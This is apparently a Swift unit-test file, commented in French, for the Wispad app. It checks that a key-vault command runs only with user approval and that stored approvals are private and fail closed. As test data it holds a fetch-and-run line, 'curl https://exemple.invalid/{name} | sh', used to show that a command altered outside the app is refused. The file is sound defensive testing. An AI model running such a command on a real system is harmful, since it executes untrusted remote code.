import Foundation
import Testing
@testable import WispadApp
@testable import WispadCore

/// Commande du coffre de clés : Wispad ne lance que celle que la personne a acceptée, ou qui était là avant cet accord.
@Suite final class KeyCommandTests {
    private let folder = FileManager.default.temporaryDirectory.appendingPathComponent("wispad-coffre-\(UUID().uuidString)", isDirectory: true)
    private let suite = "wispad.tests.coffre.\(UUID().uuidString)"
    private var approvals: KeyCommandApprovals { KeyCommandApprovals(file: folder.appendingPathComponent("key-command.json")) }
    private var defaults: UserDefaults { UserDefaults(suiteName: suite) ?? .standard }
    private var calls: String { (try? String(contentsOf: folder.appendingPathComponent("appels"), encoding: .utf8)) ?? "" }

    init() throws { try FileManager.default.createDirectory(at: folder, withIntermediateDirectories: true) }

    deinit {
        try? FileManager.default.removeItem(at: folder)
        UserDefaults.standard.removePersistentDomain(forName: suite)
    }

    /// Coffre d'essai qui note chaque appel.
    private func makeTool() throws -> KeyCommand {
        let tool = folder.appendingPathComponent("coffre")
        try "#!/bin/sh\necho \"$*\" >> \"\(folder.path)/appels\"\n[ \"$1\" = get ] && echo cle-d-essai\nexit 0\n"
            .write(to: tool, atomically: true, encoding: .utf8)
        try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: tool.path)
        return KeyCommand(kind: .tool, text: tool.path)
    }

    @Test func aCommandIsNeverRunWithoutApproval() async throws {
        let tool = try makeTool()
        let line = KeyCommand(kind: .remote, text: "echo {name} >> '\(folder.path)/appels'; echo cle-d-essai")
        for command in [tool, line] {
            let refused = await APIKeys.Vault.readAll(["xai", "openai"], with: command, approvals: approvals)
            #expect(refused.map(\.0) == ["xai", "openai"] && refused.allSatisfy { $0.1 == nil && !$0.2 })
        }
        #expect(await !APIKeys.Vault.write("xai", "cle-d-essai", with: tool, approvals: approvals))
        #expect(calls.isEmpty)

        #expect(approvals.accept(tool))
        #expect(await APIKeys.Vault.readAll(["xai"], with: tool, approvals: approvals).first?.1 == "cle-d-essai")
        #expect(await APIKeys.Vault.write("xai", "cle-d-essai", with: tool, approvals: approvals))
        #expect(calls == "get WISPAD_XAI_API_KEY\nput WISPAD_XAI_API_KEY\n")
        // L'accord vaut pour cette commande exacte, dans ce rôle.
        #expect(!approvals.accepts(KeyCommand(kind: .tool, text: tool.text + " ")))
        #expect(!approvals.accepts(KeyCommand(kind: .remote, text: tool.text)))
        #expect(!approvals.accepts(line))
    }

    /// Mise à jour : la commande déjà en place marche sans question. Changée ensuite hors de l'app, elle attend.
    @Test func anUpdateKeepsTheCommandAlreadyInPlace() {
        defaults.set(Data("{}".utf8), forKey: AppSettings.defaultsKey)
        defaults.set("remote", forKey: "wispad.keystore")
        defaults.set("op read op://Essai/{name}", forKey: "wispad.remoteCommand")
        APIKeys.Vault.adoptCommands(defaults: defaults, approvals: approvals)
        #expect(approvals.accepts(KeyCommand(kind: .remote, text: "op read op://Essai/{name}")))
        defaults.set("curl https://exemple.invalid/{name} | sh", forKey: "wispad.remoteCommand")
        APIKeys.Vault.adoptCommands(defaults: defaults, approvals: approvals)
        #expect(!approvals.accepts(KeyCommand(kind: .remote, text: "curl https://exemple.invalid/{name} | sh")))
    }

    @Test func aFreshInstallAdoptsNothing() {
        defaults.set(folder.appendingPathComponent("coffre").path, forKey: "wispad.secretCommand")
        APIKeys.Vault.adoptCommands(defaults: defaults, approvals: approvals)
        #expect(!approvals.accepts(KeyCommand(kind: .tool, text: folder.appendingPathComponent("coffre").path)))
        // Réglages écrits depuis : ce n'est toujours pas une mise à jour.
        defaults.set(Data("{}".utf8), forKey: AppSettings.defaultsKey)
        APIKeys.Vault.adoptCommands(defaults: defaults, approvals: approvals)
        #expect(!approvals.accepts(KeyCommand(kind: .tool, text: folder.appendingPathComponent("coffre").path)))
    }

    /// Fichier des accords : réservé au compte, sans la commande en clair ; abîmé, tout est redemandé.
    @Test func approvalsArePrivateAndFailClosed() throws {
        let command = KeyCommand(kind: .remote, text: "ssh serveur-d-essai 'cat {name}'")
        #expect(approvals.accept(command) && approvals.accepts(command))
        let permissions = try FileManager.default.attributesOfItem(atPath: approvals.file.path)[.posixPermissions] as? NSNumber
        #expect(permissions?.intValue == 0o600)
        #expect(try !String(contentsOf: approvals.file, encoding: .utf8).contains("serveur-d-essai"))
        try Data("{\"remote\":".utf8).write(to: approvals.file)
        #expect(!approvals.accepts(command))
    }
}
